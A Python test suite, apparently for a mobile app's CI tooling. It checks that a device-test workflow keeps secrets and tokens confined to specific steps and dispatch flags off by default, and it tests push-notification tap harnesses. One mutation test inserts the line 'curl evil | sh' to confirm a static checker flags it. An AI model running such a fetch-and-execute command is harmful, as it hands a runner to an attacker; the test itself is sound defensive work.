        android = '        run: python3 -I -S -B tools/may_release/device_tests.py run --scenarios "$MAY_SCENARIOS"\n'
        self.flagged(self.text.replace(line, "").replace(android, line + android), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, ""), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, line.replace("ios_log_changes", "ios_diagnostics")), "a secret, variable")
        block = self.text[self.text.index("      ios_log_changes:\n"):self.text.index("      tidy_file_taxes:\n")]
        self.assertTrue(block.endswith("        type: boolean\n        default: false\n"), "off unless dispatched on")
        self.flagged(self.text.replace(block, block.replace("default: false", "default: true")), message)
        self.flagged(self.text.replace(block, ""), message)

    def test_the_loop_census_is_its_own_boolean_off_unless_dispatched_read_by_the_ios_scenarios_step_alone(self):
        """N, 31 Oct: the debug Playground's loop census is asked for only on an evidence run."""
        message = "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans"
        line = "          MAY_IOS_LOOP_CENSUS: ${{ inputs.ios_loop_census }}\n"
        self.assertEqual(self.text.count(line), 1)
        android = '        run: python3 -I -S -B tools/may_release/device_tests.py run --scenarios "$MAY_SCENARIOS"\n'
        self.flagged(self.text.replace(line, "").replace(android, line + android), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, ""), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, line.replace("ios_loop_census", "ios_log_changes")), "a secret, variable")
        block = self.text[self.text.index("      ios_loop_census:\n"):self.text.index("      ios_notif_spike:\n")]
        self.assertTrue(block.endswith("        type: boolean\n        default: false\n"), "off unless dispatched on")
        self.flagged(self.text.replace(block, block.replace("default: false", "default: true")), message)
        self.flagged(self.text.replace(block, ""), message)

    def test_the_notification_spike_is_its_own_boolean_off_unless_dispatched_read_by_the_ios_scenarios_step_alone(self):
        """Coordinator, 2 Nov: the spike runs instead of the iOS scenarios, so only a dispatch that asks for it."""
        message = "ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans"
        line = "          MAY_IOS_NOTIF_SPIKE: ${{ inputs.ios_notif_spike }}\n"
        self.assertEqual(self.text.count(line), 2, "the iOS build step (the tapper) and the iOS scenarios step")
        android = '        run: python3 -I -S -B tools/may_release/device_tests.py run --scenarios "$MAY_SCENARIOS"\n'
        self.flagged(self.text.replace(line, "").replace(android, line + android), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, ""), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, line.replace("ios_notif_spike", "ios_loop_census")), "a secret, variable")
        block = self.text[self.text.index("      ios_notif_spike:\n"):self.text.index("      ios_push_tap:\n")]
        self.assertTrue(block.endswith("        type: boolean\n        default: false\n"), "off unless dispatched on")
        self.flagged(self.text.replace(block, block.replace("default: false", "default: true")), message)
        self.flagged(self.text.replace(block, ""), message)

    def test_the_push_tap_spike_is_its_own_boolean_off_unless_dispatched_read_by_the_ios_scenarios_step_alone(self):
        """Coordinator, 3 Nov: the push-tap spike runs instead of the iOS scenarios, so only a dispatch that asks."""
        message = "ios_notif_spike, ios_push_tap and tidy_file_taxes booleans"
        line = "          MAY_IOS_PUSH_TAP: ${{ inputs.ios_push_tap }}\n"
        self.assertEqual(self.text.count(line), 1, "the iOS scenarios step alone")
        android = '        run: python3 -I -S -B tools/may_release/device_tests.py run --scenarios "$MAY_SCENARIOS"\n'
        self.flagged(self.text.replace(line, "").replace(android, line + android), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, ""), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, line.replace("ios_push_tap", "ios_notif_spike")), "a secret, variable")
        build = "          MAY_IOS_NOTIF_SPIKE: ${{ inputs.ios_notif_spike }}\n        run: python3 -I -S -B tools/may_release/device_tests.py build"
        self.assertEqual(self.text.count(build), 1)
        self.flagged(self.text.replace(build, line + build), "a secret, variable or env entry")
        block = self.text[self.text.index("      ios_push_tap:\n"):self.text.index("      tidy_file_taxes:\n")]
        self.assertTrue(block.endswith("        type: boolean\n        default: false\n"), "off unless dispatched on")
        self.flagged(self.text.replace(block, block.replace("default: false", "default: true")), message)
        self.flagged(self.text.replace(block, ""), message)

    def test_android_slow_typing_is_its_own_boolean_off_unless_dispatched_read_by_the_android_scenarios_step_alone(self):
        """M and the coordinator, 6 Nov (#1785): a control run, so only a dispatch that asks."""
        message = "ios_notif_spike, ios_push_tap and tidy_file_taxes booleans"
        line = "          MAY_ANDROID_SLOW_TYPING: ${{ inputs.android_slow_typing }}\n"
        self.assertEqual(self.text.count(line), 1, "the Android scenarios step alone")
        self.flagged(self.text.replace(line, ""), "a secret, variable or env entry")
        ios = "          MAY_IOS_PUSH_TAP: ${{ inputs.ios_push_tap }}\n"
        self.flagged(self.text.replace(ios, ios + line), "a secret, variable or env entry")
        block = self.text[self.text.index("      android_slow_typing:\n"):self.text.index("      tidy_file_taxes:\n")]
        self.assertTrue(block.endswith("        type: boolean\n        default: false\n"), "off unless dispatched on")
        self.flagged(self.text.replace(block, block.replace("default: false", "default: true")), message)
        self.flagged(self.text.replace(block, ""), message)

    def test_the_ios_build_step_reads_the_spike_input_alone(self):
        """Coordinator, 3 Nov: the build step builds the spike's springboard tapper, with no secret, only for the spike."""
        step = ("      - name: Build May Playground for the simulator without secrets\n        env:\n"
                "          MAY_IOS_NOTIF_SPIKE: ${{ inputs.ios_notif_spike }}\n        run: ")
        self.assertEqual(self.text.count(step), 1)
        bare = "      - name: Build May Playground for the simulator without secrets\n        run: "
        spike = "          MAY_IOS_NOTIF_SPIKE: ${{ inputs.ios_notif_spike }}\n"
        message = "a secret, variable or env entry"
        self.flagged(self.text.replace(step, bare), message)
        self.flagged(self.text.replace(step, step.replace(spike, spike + "          MAY_IOS_DIAGNOSTICS: ${{ inputs.ios_diagnostics }}\n")),
                     message)
        self.flagged(self.text.replace(step, step.replace(spike, spike + "          MAY_APP_READ_KEY: ${{ secrets.MAY_APP_READ_KEY }}\n")),
                     message)
        judge = "      - name: Judge the agent scenarios\n        env:\n"
        self.assertEqual(self.text.count(judge), 2)
        self.flagged(self.text.replace(step, bare).replace(judge, "@@", 1).replace(judge, judge + spike).replace(
            "@@", judge), message)  # moved from the build step into the iOS judge step
        android = "      - name: Build May Playground for the emulator without secrets\n        run: "
        self.assertEqual(self.text.count(android), 1)
        self.flagged(self.text.replace(step, bare).replace(android, android.replace("        run: ", "        env:\n" + spike + "        run: ")),
                     message)

    def test_the_sign_in_secret_stays_in_the_scenarios_step(self):
        line = "          MAY_TEST_SIGNIN_SECRET: ${{ secrets.MAY_TEST_SIGNIN_SECRET }}\n"
        step = "      - name: Encrypt the report to the renders public key\n        env:\n"
        self.assertEqual((self.text.count(step), self.text.count(line)), (2, 3),
                         "one seal per device job; the secret in each scenarios step and the tidy step")
        self.flagged(self.text.replace(line, "", 1).replace(step, step + line, 1), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, "", 2).replace(step, step + line), "a secret, variable or env entry")
        build = "      - name: Build May Playground for the emulator without secrets\n"
        self.flagged(self.text.replace(build, build + "        env:\n" + line.replace("MAY_TEST", "MAY_TEST", 1)),
                     "a secret, variable or env entry")

    def test_the_tidy_job_runs_alone_with_the_sign_in_secret_in_its_one_step(self):
        """Coordinator, 26 Oct: a one-off clean-up of the test account's "file taxes" task, dispatched once, through the
        test-session path: the secret in its step's environment, never an argument, and no device job beside it."""
        self.assertIn("      tidy_file_taxes:\n", self.text)
        tidy = self.text[self.text.index("\n  tidy:\n"):self.text.index("\n  android:\n") + 1]
        self.assertIn("    if: ${{ inputs.tidy_file_taxes }}\n", tidy)
        self.assertIn("        run: python3 -I -S -B tools/may_release/device_tests.py tidy\n", tidy)
        self.assertEqual(self.text.count("    needs: admission\n    if: ${{ !inputs.tidy_file_taxes }}\n"), 2,
                         "neither device job runs with it")
        secret = "          MAY_TEST_SIGNIN_SECRET: ${{ secrets.MAY_TEST_SIGNIN_SECRET }}\n"
        self.flagged(self.text.replace("    if: ${{ inputs.tidy_file_taxes }}\n", ""), "a condition")
        self.flagged(self.text.replace("    if: ${{ !inputs.tidy_file_taxes }}\n", "", 1), "a condition")
        self.flagged(self.text.replace(" && !inputs.tidy_file_taxes }}", " }}"), "a condition")
        self.flagged(self.text.replace(tidy, tidy.replace(secret, "")), "a secret, variable or env entry")
        self.flagged(self.text.replace(tidy, tidy.replace("    permissions:\n      contents: read\n",
                                                          "    permissions:\n      contents: read\n      actions: read\n")),
                     "permissions are not exactly read-only")
        self.flagged(self.text.replace(tidy, tidy.replace("device_tests.py tidy", 'device_tests.py tidy "$X"')),
                     "runs something other")
        self.flagged(self.text.replace(tidy, tidy.replace("timeout-minutes: 10", "timeout-minutes: 60")), "a timeout")
        step = "      - name: Remove the leftover note lines from the test account's file taxes task\n        env:\n"
        self.flagged(self.text.replace(tidy, tidy.replace(step, step + "          CLAUDE_CODE_OAUTH_TOKEN: ${{ secrets."
                                                          "CLAUDE_CODE_OAUTH_TOKEN }}\n")),
                     "a secret, variable or env entry")

    def test_the_release_token_stays_in_the_release_step(self):
        line = "          MAY_RENDERS_RELEASE_TOKEN: ${{ steps.renders-release.outputs.token || secrets.MAY_RENDERS_RELEASE_TOKEN }}\n"
        push = "          MAY_APP_RENDERS_WRITE_KEY: ${{ secrets.MAY_APP_RENDERS_WRITE_KEY }}\n"
        self.assertEqual(self.text.count(line), 1)
        self.flagged(self.text.replace(line, "").replace(push, push + line), "a secret, variable or env entry")
        self.flagged(self.text.replace("publish.py device-release", "publish.py device-push"), "runs something other")

    def test_the_claude_token_and_model_stay_in_the_agent_and_judge_steps(self):
        line = "          CLAUDE_CODE_OAUTH_TOKEN: ${{ secrets.CLAUDE_CODE_OAUTH_TOKEN }}\n"
        model = "          MAY_DEVICE_TESTS_MODEL: ${{ vars.MAY_DEVICE_TESTS_MODEL }}\n"
        judge = "      - name: Judge the agent scenarios\n        env:\n"
        seal = "      - name: Encrypt the report to the renders public key\n        env:\n"
        self.assertEqual((self.text.count(line), self.text.count(model), self.text.count(judge)), (4, 4, 2))
        moved = self.text.replace(judge + line, judge, 1).replace(seal, seal + line, 1)
        self.flagged(moved, "a secret, variable or env entry")
        self.flagged(self.text.replace(judge + line + model, judge + line, 1).replace(seal, seal + model, 1),
                     "a secret, variable or env entry")
        self.flagged(self.text.replace(judge + line + model, judge + line).replace(seal, seal + model),
                     "a secret, variable or env entry")
        self.flagged(self.text.replace(model, "", 1).replace(seal, seal + model), "a secret, variable or env entry")
        ios = self.text.index("\n  ios:\n")
        head, tail = self.text[:ios], self.text[ios:]
        self.flagged(head + tail.replace(judge + line + model, judge + line).replace(seal, seal + model),
                     "a secret, variable or env entry")
        self.flagged(self.text.replace(line, "", 1), "a secret, variable or env entry")
        self.flagged(self.text.replace("device_tests.py judge", "device_tests.py seal"), "runs something other")

    def test_variables_stay_in_their_steps(self):
        line = "          MAY_STAGING_API_URL: ${{ vars.MAY_STAGING_API_URL }}\n"
        build = "      - name: Build May Playground for the emulator without secrets\n"
        self.assertEqual(self.text.count(line), 3, "each scenarios step and the tidy step")
        self.flagged(self.text.replace(line, "", 1).replace(build, build + "        env:\n" + line),
                     "a secret, variable or env entry")

    def test_the_ios_job_holds_the_claude_token_in_its_agent_and_judge_steps_alone(self):
        ios = self.text.partition("\n  ios:\n")[2].partition("\n  publish:\n")[0]
        token = "          CLAUDE_CODE_OAUTH_TOKEN: ${{ secrets.CLAUDE_CODE_OAUTH_TOKEN }}\n"
        build = "      - name: Build May Playground for the simulator without secrets\n"
        self.assertEqual(ios.count(token), 2)
        self.flagged(self.text.replace(build, build + "        env:\n" + token), "a secret, variable or env entry")
        ios_judge = ios.partition("      - name: Judge the agent scenarios\n        env:\n")[2].partition("        run:")[0]
        self.flagged(self.text.replace("      - name: Judge the agent scenarios\n        env:\n" + ios_judge +
                                       "        run: python3 -I -S -B tools/may_release/device_tests.py judge --platform ios",
                                       "      - name: Judge the agent scenarios\n        env:\n" +
                                       ios_judge.replace(token, "") +
                                       "        run: python3 -I -S -B tools/may_release/device_tests.py judge --platform ios"),
                     "a secret, variable or env entry")
        self.flagged(self.text.replace("may-device-sealed/ios.age", "may-device-out"), "hands over something")
        self.flagged(self.text.replace("name: may-device-ios-${{ github.run_attempt }}\n          path: "
                                       "${{ runner.temp }}/may-device-download", "name: x\n          path: "
                                       "${{ runner.temp }}/may-device-download"), "hands over something")
        self.flagged(self.text.replace("    needs: [admission, android, ios]\n", "    needs: [admission, android]\n"),
                     "after both")
        self.flagged(self.text.replace("    runs-on: macos-15\n", "    runs-on: macos-latest\n"), "on macOS")

    def test_only_the_encrypted_report_and_the_nightly_schedule(self):
        self.flagged(self.text.replace("may-device-sealed/android.age", "may-device-out"), "hands over something")
        self.flagged(self.text.replace('"17 21 * * *"', '"*/5 * * * *"'), "one nightly schedule")
        self.flagged(self.text.replace("sudo udevadm trigger --name-match=kvm", "curl evil | sh"), "runs something other")

    def test_static_check_runs_it(self):
        with tempfile.TemporaryDirectory() as directory:
            copy = Path(directory)
            shutil.copytree(ROOT / ".github", copy / ".github")
            shutil.copytree(ROOT / "tools", copy / "tools", ignore=shutil.ignore_patterns("__pycache__"))
            path = copy / WORKFLOW
            self.assertIn(f"retention-days: {publish.VIDEO_DAYS}\n", path.read_text(), "the README names this retention")
            path.write_text(path.read_text().replace("retention-days: 7\n", "retention-days: 5\n"))
            self.assertTrue(any(p.startswith("device-tests.yml: hands over") for p in static_check.problems(copy)))


class SecretNameTests(unittest.TestCase):
    def test_the_sign_in_secret_is_refused_by_every_other_step(self):
        self.assertIn("MAY_TEST_SIGNIN_SECRET", store.SECRET_NAMES)
        with patch.dict(os.environ, {"MAY_TEST_SIGNIN_SECRET": "x"}, clear=True), self.assertRaises(store.StoreError):
            store.require_step_secrets(store.SOURCE_READ_SECRETS)

    def test_the_release_token_is_refused_by_every_other_step(self):
        self.assertIn("MAY_RENDERS_RELEASE_TOKEN", store.SECRET_NAMES)
        with patch.dict(os.environ, {"MAY_RENDERS_RELEASE_TOKEN": "x"}, clear=True), self.assertRaises(store.StoreError):
            store.require_step_secrets(("MAY_APP_RENDERS_WRITE_KEY",))


if __name__ == "__main__":
    unittest.main()


def push_open_row():
    """The push-open row as committed (off on both devices since 6 Nov), read from the list itself."""
    return next(r for r in json.loads(device_tests.SCENARIOS.read_text()) if r["id"] == "push-open")


class PushOpenChatTests(unittest.TestCase):
    """Coordinator, 6 Nov (#1788, #1794): a chat reply's notification tapped while that chat is open and scrolled up
    scrolls the chat to the reply. On Android the debug Playground posts a real notification from a broadcast."""

    TAG, CHAT, REPLY = "qa-7-a-push-open", "chat-1", "reply-2"

    class Answer:
        def __init__(self, status, data):
            self.status, self.data = status, data

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def read(self, limit):
            return json.dumps(self.data).encode()

    def fake_staging(self, replies_after=1):
        sent, reads = [], [0]
        messages = [{"author": "user", "id": "m1", "body": f"Reply with the numbers, tag {self.TAG}"},
                    {"author": "may", "id": "m2", "body": "1\n2\n3"}]

        def post(request, timeout):
            sent.append((request.full_url, json.loads(request.data)))
            messages.append({"author": "user", "id": "m3", "body": json.loads(request.data)["body"]})
            return self.Answer(202, {})

        def get(request, timeout):
            if request.full_url.endswith("/v1/agents"):
                return self.Answer(200, {"agents": [{"id": "may", "name": "May"},
                                                    {"id": self.CHAT, "name": f"Android chat {self.TAG}"}]})
            reads[0] += 1
            shown = messages + ([{"author": "may", "id": self.REPLY, "body": "Pushed."}]
                                if reads[0] >= replies_after else [])
            return self.Answer(200, {"messages": shown, "next_cursor": None})
        return post, get, sent

    def test_the_harness_sends_its_tagged_message_and_waits_for_mays_reply_to_it(self):
        post, get, sent = self.fake_staging(replies_after=3)
        waits = []
        found = device_tests.push_reply("https://s", "t", self.TAG, post, get, waits.append)
        self.assertEqual(found, (self.CHAT, self.REPLY, "Pushed."))
        self.assertEqual(sent, [(f"https://s/v1/conversations/{self.CHAT}/messages",
                                 {"client_message_id": self.TAG + "-push",
                                  "body": f"{self.TAG} push check. Reply with the word pushed."})])
        self.assertEqual(waits, [device_tests.PUSH_POLL_SECONDS] * 3)

    def test_no_reply_in_time_or_no_chat_of_its_own_is_none(self):
        post, get, _ = self.fake_staging(replies_after=10 ** 6)
        self.assertIsNone(device_tests.push_reply("https://s", "t", self.TAG, post, get, lambda s: None, seconds=10))
        post, get, sent = self.fake_staging()
        self.assertIsNone(device_tests.push_reply("https://s", "t", "qa-8-other", post, get, lambda s: None))
        self.assertEqual(sent, [], "never May's shared chat")

    def screens(self, before=False, entry=True, after=True):
        """uiautomator dumps in push_tap's order: before the broadcast, the shade, after the tap."""
        reply = '<node text="Pushed." bounds="[0,0][9,9]"/>'
        title = f'<node text="{device_tests.PUSH_TITLE}" bounds="[100,200][300,400]"/>'
        return [f"<hierarchy>{reply if before else ''}<node text='1' bounds='[0,0][1,1]'/></hierarchy>".encode(),
                f"<hierarchy>{title if entry else ''}</hierarchy>".encode(),
                f"<hierarchy>{reply if after else ''}</hierarchy>".encode()]

    def tap(self, **screens):
        calls, dumps = [], self.screens(**screens)
        with patch.object(device_tests.device_mcp, "adb", lambda config, *a, **k: calls.append(a) or (0, b"")), \
                patch.object(device_tests.device_mcp, "android_dump", lambda config: (dumps.pop(0), None)):
            facts = device_tests.push_tap("/sdk/adb", (self.CHAT, self.REPLY, "Pushed."), wait=lambda s: None)
        return facts, calls

    def test_the_tap_posts_the_replys_notification_and_taps_it_in_the_shade(self):
        facts, calls = self.tap()
        self.assertEqual(facts, {"reply": True, "posted": True, "before": False, "entry": True, "tapped": True,
                                 "after": True})
        broadcast = next(call for call in calls if "broadcast" in call)
        self.assertEqual(broadcast[:6], ("shell", "am", "broadcast", "-a", device_tests.PUSH_ACTION, "-p"))
        for key, value in (("kind", "chat_reply"), ("conversation_id", self.CHAT), ("message_id", self.REPLY)):
            self.assertEqual(broadcast[broadcast.index(key) - 1:broadcast.index(key) + 2], ("--es", key, value))
        self.assertIn(("shell", "cmd", "statusbar", "expand-notifications"), calls)
        # Run 42244126293: May shows no notification for the chat it has in front (may-app #1568): Home first.
        self.assertLess(calls.index(("shell", "input", "keyevent", "3")), calls.index(broadcast),
                        "May is sent to the background before its notification is posted")
        self.assertIn(("shell", "input", "tap", "200", "300"), calls, "the title's own element, at its centre")
        self.assertEqual(device_tests.push_verdict(facts), (200, True, False))

    def test_a_reply_on_screen_before_the_tap_could_not_be_checked_and_one_missing_after_fails(self):
        facts, _ = self.tap(before=True)
        self.assertEqual(device_tests.push_verdict(facts), (200, False, True))
        facts, _ = self.tap(after=False)
        self.assertEqual(device_tests.push_verdict(facts), (200, False, False))
        facts, calls = self.tap(entry=False)
        self.assertFalse(facts["tapped"])
        self.assertFalse(any("tap" in call for call in calls if call[:2] == ("shell", "input")))
        self.assertEqual(device_tests.push_verdict(facts), (200, False, True), "a tap the harness could not deliver")
        self.assertEqual(device_tests.push_verdict({"reply": False}), (0, False, False))

    def test_the_truth_and_the_private_diag_say_fixed_words_alone(self):
        row = push_open_row()
        facts = dict.fromkeys(device_tests.PUSH_FACTS, True)
        facts["before"] = False
        entry = {"server": []}
        device_tests.server_reads(row, entry, "https://s", "t", self.TAG, None, None, None,
                                  lambda base, token, tag: ["succeeded", "succeeded"], None, facts)
        self.assertEqual(entry["server"][-1], {"get": device_tests.PUSH_PATH, "status": 200, "pass": True})
        self.assertIn("after the harness tapped the notification of May's reply, the chat showed that reply: "
                      "confirmed", device_tests.truth_lines(row, entry))
        lines = device_tests.push_lines(facts).decode()
        self.assertTrue(lines.startswith("== push tap ==\n"))
        self.assertNotIn(self.CHAT, lines)
        self.assertEqual(device_tests.push_lines(None), b"")

    def test_the_row_is_off_on_both_devices_with_its_own_chat_and_the_push_truth(self):
        """Samuel's call, 6 Nov: its chats and reply notifications reached his phone, for an edge case. Off on both."""
        row = push_open_row()
        self.assertEqual((row["push"], row["platforms"], row["chat"]), ("open-chat", [], True))
        self.assertIn(device_tests.PUSH_TRUTH, row["truth"])
        for platform in ("android", "ios"):
            self.assertNotIn("push-open", [r["id"] for r in device_tests.scenarios("all", platform)])
        rows = json.loads(device_tests.SCENARIOS.read_text())
        for change in ({"platforms": ["ios"]}, {"push": "other"}, {"truth": [{"delivery": "succeeded"}]}, {"chat": False}):
            with self.subTest(change=change):
                broken = [dict(r, **change) if r["id"] == "push-open" else r for r in rows]
                with tempfile.TemporaryDirectory() as raw:
                    path = Path(raw) / "s.json"
                    path.write_text(json.dumps(broken))
                    with patch.object(device_tests, "SCENARIOS", path), self.assertRaises(DeviceTestsError):
                        device_tests.scenarios()


class PushOpenChatIosTests(unittest.TestCase):
    """The iOS side (may-app #1797's running trigger): the ids in the app's Documents file, one notifyutil post, the
    hook's line, and a look-only agent's hierarchy before and after."""

    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.container = Path(self.directory.name) / "data"
        (self.container / "Documents").mkdir(parents=True)

    def tearDown(self):
        self.directory.cleanup()

    def tap(self, said=b"push-tap fixture=file delivered completion_on_main=true", before="", after="text='Pushed.' | (1, 2)",
            reply=("chat-1", "reply-2", "Pushed.")):
        posted, written, looks = [], [], [before, after]

        def quiet(argv, log, env=None, **kwargs):
            posted.append(argv)
            written.append(json.loads((self.container / "Documents" / device_tests.PUSH_FILE).read_text()))
            return subprocess.CompletedProcess(argv, 0)

        with patch.object(device_tests, "bounded_output",
                          lambda argv, env, **k: (0, str(self.container).encode() + b"\n")):
            facts = device_ios.push_tap("udid-1", {}, reply, lambda: looks.pop(0), Path(self.directory.name) / "log",
                                        lines=lambda udid, env, start: said, quiet=quiet, sleep=lambda s: None)
        return facts, posted, written

    def test_the_tap_writes_the_ids_posts_the_trigger_once_and_removes_the_file(self):
        facts, posted, written = self.tap()
        self.assertEqual(facts, {"reply": True, "posted": True, "before": False, "entry": True, "tapped": True,
                                 "after": True})
        self.assertEqual(posted, [["xcrun", "simctl", "spawn", "udid-1", "notifyutil", "-p", device_tests.PUSH_TRIGGER]])
        self.assertEqual(written, [{"kind": "chat_reply", "conversation_id": "chat-1", "message_id": "reply-2"}])
        self.assertFalse((self.container / "Documents" / device_tests.PUSH_FILE).exists())
        self.assertEqual(device_tests.push_verdict(facts), (200, True, False))

    def test_off_main_unanswered_or_no_line(self):
        facts, _, _ = self.tap(said=b"push-tap fixture=file delivered completion_on_main=false")
        self.assertEqual(device_tests.push_verdict(facts), (200, False, False), "off the main thread is a fail")
        for said in (b"push-tap fixture=file unanswered", b"push-tap fixture=file unreadable", b""):
            with self.subTest(said=said):
                facts, _, _ = self.tap(said=said)
                self.assertEqual(device_tests.push_verdict(facts), (200, False, True), "never a pass")

    def test_the_reply_on_screen_before_could_not_be_checked_and_missing_after_fails(self):
        facts, _, _ = self.tap(before="desc='Pushed.' | (1, 2)")
        self.assertEqual(device_tests.push_verdict(facts), (200, False, True))
        facts, _, _ = self.tap(after="text='1' | (1, 2)")
        self.assertEqual(device_tests.push_verdict(facts), (200, False, False))
        facts, posted, _ = self.tap(reply=None)
        self.assertEqual((device_tests.push_verdict(facts), posted), ((0, False, False), []))

    def test_a_commit_without_the_trigger_skips_the_row_on_ios(self):
        """Run 42221581609: found wherever the checkout names it, read at run time (no may-app path is named here)."""
        source = Path(self.directory.name) / "src"
        self.assertFalse(device_tests.push_hooked(source))
        one, two = source / "ios/A/One.swift", source / "ios/B/Two.swift"
        one.parent.mkdir(parents=True)
        two.parent.mkdir(parents=True)
        one.write_text("listen(CFNotificationCenterGetDarwinNotifyCenter())\n")
        self.assertFalse(device_tests.push_hooked(source), "a listener alone, with no trigger named")
        two.write_text(f'let trigger = "{device_tests.PUSH_TRIGGER}"\n')
        self.assertTrue(device_tests.push_hooked(source))
        one.write_text("let other = 1\n")
        self.assertFalse(device_tests.push_hooked(source), "the name alone, with no listener")
        one.unlink()
        one.symlink_to(two)
        (source / "ios/C").mkdir()
        (source / "ios/C/Big.swift").write_bytes(device_tests.PUSH_HOOK_MARK + b" " * device_tests.MAX_SWIFT_BYTES)
        self.assertFalse(device_tests.push_hooked(source), "never through a link or an oversized file")
        self.assertIn(device_tests.NO_PUSH_HOOK, publish.REASONS)
        self.assertTrue(device_tests.NO_PUSH_HOOK.startswith("skipped: "))


class PushReportTests(unittest.TestCase):
    """Coordinator, 6 Nov (run 42228230126): the push facts go into report.json, yes/no alone, and the push truth's
    verdict says its own reason, never the agenda's or a server lookup's."""

    FACTS = dict(dict.fromkeys(device_tests.PUSH_FACTS, True), before=False)  # a tap that passed

    def settled(self, **facts):
        row = push_open_row()
        entry = {"server": [], "delivery": ["succeeded", "succeeded"]}
        device_tests.server_reads(row, entry, "https://s", "t", "qa-1-a-push-open", None, None, None,
                                  lambda base, token, tag: ["succeeded", "succeeded"], None, dict(self.FACTS, **facts))
        return entry, device_tests.combined(entry, {"outcome": "completed", "actions": 9}, ("pass", "ok"), sends=True)

    def test_each_outcome_has_its_own_reason_and_the_facts_are_in_the_row(self):
        for facts, expected in (({}, {"verdict": "pass", "reason": None}),
                                ({"reply": False}, {"verdict": "fail", "reason": device_tests.PUSH_NO_REPLY}),
                                ({"before": True}, {"verdict": device_tests.UNVERIFIED, "reason": device_tests.PUSH_BEFORE}),
                                ({"entry": False}, {"verdict": device_tests.UNVERIFIED,
                                                    "reason": device_tests.PUSH_UNDELIVERED}),
                                # iOS alone: the hook delivered the tap (entry) with its completion off main.
                                ({"tapped": False}, {"verdict": "fail", "reason": device_tests.PUSH_OFF_MAIN}),
                                # Android's own tap that did not land: entry false too, so unverified, never a fail.
                                ({"tapped": False, "entry": False}, {"verdict": device_tests.UNVERIFIED,
                                                                     "reason": device_tests.PUSH_UNDELIVERED}),
                                ({"posted": False}, {"verdict": device_tests.UNVERIFIED,
                                                     "reason": device_tests.PUSH_UNDELIVERED}),
                                ({"after": False}, {"verdict": "fail", "reason": device_tests.PUSH_NOT_SHOWN})):
            with self.subTest(facts=facts):
                entry, verdict = self.settled(**facts)
                self.assertEqual(verdict, expected)
                self.assertEqual(entry["push"], dict(self.FACTS, **facts))
                self.assertTrue(all(type(v) is bool for v in entry["push"].values()))

    def test_publish_takes_the_facts_as_yes_or_no_alone(self):
        row = {"id": "push-open", "verdict": "fail", "reason": device_tests.PUSH_NOT_SHOWN, "videos": [],
               "screenshots": [], "server": [{"get": device_tests.PUSH_PATH, "status": 200}],
               "push": dict(self.FACTS, after=False)}
        with tempfile.TemporaryDirectory() as raw:
            path = Path(raw) / "report.json"
            for push, ok in ((row["push"], True), (dict(row["push"], extra=True), False),
                             (dict(row["push"], after="no"), False), ({"reply": True}, False)):
                with self.subTest(push=push):
                    path.write_text(json.dumps({"device": "android", "scenarios": [dict(row, push=push)]}))
                    if ok:
                        publish.device_report(path, set(), {"push-open": "Push"})
                    else:
                        with self.assertRaises(PublishError):
                            publish.device_report(path, set(), {"push-open": "Push"})


class AndroidTapNotLandedTests(PushOpenChatTests):
    """Review of #210: on Android, tapped is adb's own tap, so one that did not land is the harness's, never May's."""

    def test_an_adb_tap_that_fails_is_undelivered_never_off_main(self):
        dumps = self.screens()

        def adb(config, *args, **kwargs):
            return (1, b"") if args[:3] == ("shell", "input", "tap") else (0, b"")
        with patch.object(device_tests.device_mcp, "adb", adb), \
                patch.object(device_tests.device_mcp, "android_dump", lambda config: (dumps.pop(0), None)):
            facts = device_tests.push_tap("/sdk/adb", (self.CHAT, self.REPLY, "Pushed."), wait=lambda s: None)
        self.assertEqual((facts["entry"], facts["tapped"], facts["after"]), (False, False, False))
        self.assertEqual(device_tests.push_verdict(facts), (200, False, True))
        self.assertEqual(device_tests.push_reason(facts), device_tests.PUSH_UNDELIVERED)
